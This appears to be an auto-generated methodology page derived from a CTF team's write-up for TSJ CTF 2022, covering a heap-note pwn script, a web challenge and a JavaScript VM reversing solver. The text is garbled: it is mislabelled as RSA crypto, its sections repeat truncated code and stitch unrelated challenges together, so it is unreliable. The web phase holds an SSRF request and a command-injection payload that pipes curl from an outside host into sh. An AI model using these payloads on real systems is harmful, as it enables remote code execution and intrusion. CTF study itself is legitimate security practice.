# TSJ CTF 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FA5EFA6BB339566A`
> Repository: balsn/ctf_writeup
> Original path: 20220226-tsjctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20220226-tsjctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20220226 Tsjctf
**Difficulty:** 

## Description

!/usr/bin/python2 from pwn import * r = remote('{target_ip}', 10102) def create_note(n, l, c): r.recvuntil('>') r.sendline("1") r.recvuntil('Your Name:') r.send(n) r.recvuntil('Note length:') r.sendline(str(l)) r.recvuntil('Note:') r.send(c) def edit_note(i, n, c): r.recvuntil('>') r.sendline("3") r.recvuntil('ID:') r.sendline(str(i)) print r.recvuntil('Name:') r.send(n) print r.recvuntil(':') r.send(c) def delete_note(i): r.recvuntil('>') r.sendline("4") r.recvuntil('ID:') r.sendline(str(i)) def list_note(): r.recvuntil('>') r.sendline("2") create_note("n1", 1152, 'a') create_note("n2", 1152, 'a') delete_note(0) create_note("n3", 1152, 'a') list_note() r.recvuntil('a') a = r.recvline() ba

## Concept

!/usr/bin/python2 from pwn import * r = remote('{target_ip}', 10102) def create_note(n, l, c): r.recvuntil('>') r.sendline("1") r.recvuntil('Your Name:') r.send(n) r.recvuntil('Note length:') r.sendline(str(l)) r.recvuntil('Note:') r.send(c) def edit_note(i, n, c): r.recvuntil('>') r.sendline("3") r.recvuntil('ID:') r.sendline(str(i)) print r.recvuntil('Name:') r.send(n) print r.recvuntil(':') r.send(c) def delete_note(i): r.recvuntil('>') r.sendline("4") r.recvuntil('ID:') r.sendline(str(i)) def list_note(): r.recvuntil('>') r.sendline("2") create_note("n1", 1152, 'a') create_note("n2", 1152, 'a') delete_note(0) create_note("n3", 1152, 'a') list_note() r.recvuntil('a') a = r.recvline() ba

## Objective

Reproduce the documented solution for TSJ CTF 2022 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nimja at Nantou
- javascript_vm
- javascript_vm (command 2)
- javascript_vm (command 3)

## Tools

curl, python, pwntools, file

## Phases

### analysis: Nimja at Nantou

Use # to bypass the appended hello Then get the key T$J_CTF_15_FUN_>_<_bY_Th3_wAy_IT_is_tHE_KEEEEEEEY_n0t_THE_flag Use double slash to bypass proxy's limit, and use {"service":["xxx"]} to bypass sanitizeShellString. <REDACTED_FLAG>

Documented artifact:
POST /hello-from-the-world/get_hello?host=http://localhost/%23 HTTP/1.1
Host: xxx
Connection: close
Content-Length: 0

**Expected:** POST /service-info//admin HTTP/1.1
Host: xxx
Connection: close
Content-Length: 114

{"service":["|`curl kaibro.tw/yy|sh`|"],"key": "T$J_CTF_15_FUN_>_<_bY_Th3_wAy_IT_is_tHE_KEEEEEEEY_n0t_THE_flag"}

### analysis: javascript_vm

test test2 sol.py import string f = open('test') flag = [] a = [] b = [] for i in f.readlines(): c,d = i.split() flag.append(int(c)) a.append(int(d)) print int(c),d f = open('test2') for i in f.readlines(): c,d = i.split() b.append(int(d)) ans = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOP" print len(ans) index = [] out = ['0'] * 52 for i in range(51): j = b[i] - a[i] ii = (j+1) % 256 k = chr(ord('0') + ii) print k ii = ans.find(k) enc = flag[i] q = a[i] t = enc - q print ii print chr((

Documented artifact:
127 127
148 148
212 178
242 182
247 182
175 169
152 148
186 187
158 156
215 146
133 130
179 133
251 216
221 175
207 146
183 107
230 156
94 91
3 202
175 125
216 191
179 179
195 126
183 123
190 144
162 116
189 117
81 81
170 124
152 152
209 205
164 118
196 141
160 157
98 92
97 97
87 81
145 139
88 23
157 158
248 202
197 144
175 116
136 130
180 125
186 123
233 187
175 105
223 158
169 166
185 139
217 149

### analysis: javascript_vm (command 2)

test test2 sol.py import string f = open('test') flag = [] a = [] b = [] for i in f.readlines(): c,d = i.split() flag.append(int(c)) a.append(int(d)) print int(c),d f = open('test2') for i in f.readlines(): c,d = i.split() b.append(int(d)) ans = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOP" print len(ans) index = [] out = ['0'] * 52 for i in range(51): j = b[i] - a[i] ii = (j+1) % 256 k = chr(ord('0') + ii) print k ii = ans.find(k) enc = flag[i] q = a[i] t = enc - q print ii print chr((

Documented artifact:
127 130
148 171
212 178
242 250
247 244
175 173
152 155
186 236
158 210
215 204
133 149
179 138
251 215
221 226
207 194
183 138
230 158
94 115
3 2
175 186
216 192
179 207
195 193
183 143
190 152
162 171
189 187
81 144
170 141
152 158
209 9
164 187
196 171
160 216
98 157
97 118
87 133
145 168
88 48
157 229
248 228
197 162
175 138
136 180
180 178
186 187
233 253
175 132
223 174
169 223
185 212
217 221

### analysis: javascript_vm (command 3)

test test2 sol.py import string f = open('test') flag = [] a = [] b = [] for i in f.readlines(): c,d = i.split() flag.append(int(c)) a.append(int(d)) print int(c),d f = open('test2') for i in f.readlines(): c,d = i.split() b.append(int(d)) ans = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOP" print len(ans) index = [] out = ['0'] * 52 for i in range(51): j = b[i] - a[i] ii = (j+1) % 256 k = chr(ord('0') + ii) print k ii = ans.find(k) enc = flag[i] q = a[i] t = enc - q print ii print chr((

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20220226-tsjctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20220226-tsjctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
